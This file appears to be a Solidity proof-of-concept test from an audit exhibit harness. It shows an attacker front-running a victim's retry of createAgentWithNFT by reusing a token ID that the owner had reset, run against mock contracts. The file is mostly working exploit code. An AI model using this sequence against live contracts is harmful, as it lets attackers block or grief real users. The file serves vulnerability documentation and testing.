// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L05_r2 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xBEEF);
    address attacker = address(0xBAD);
    uint256 constant TOKEN_ID = 1;
    bytes32 constant PROJECT_ID_1 = keccak256("p1");
    bytes32 constant PROJECT_ID_2 = keccak256("p2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();

        // Victim creates agent with NFT (consumes tokenId)
        vm.prank(victim);
        blueprint.createAgentWithNFT(PROJECT_ID_1, "proposal1", address(0), "url1", TOKEN_ID);

        // Owner resets to free the tokenId
        blueprint.resetAgentCreationStatus(victim, TOKEN_ID);

        // Before probe: victim creates with a different fresh tokenId
        uint256 tokenY = 2;
        nft.mint(victim, tokenY);
        bytes32 projectIdY = keccak256("pY");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectIdY, "proposalY", address(0), "urlY", tokenY
        );
        vm.prank(victim);
        bool okBefore = _probe("victimRetry", address(blueprint), dataBefore);
        assertTrue(okBefore, "probe before failed");

        // Attack: attacker front-runs victim's retry with TOKEN_ID
        bytes memory dataAttack = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJECT_ID_2, "proposal2", address(0), "url2", TOKEN_ID
        );
        vm.prank(attacker);
        (bool okAttack, ) = address(blueprint).call(dataAttack);
        assertTrue(okAttack, "attacker front-run failed");

        // After probe: victim's retry should now revert
        vm.prank(victim);
        bool okAfter = _probe("victimRetry", address(blueprint), dataAttack);
        assertFalse(okAfter, "victim retry succeeded");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
    }
}
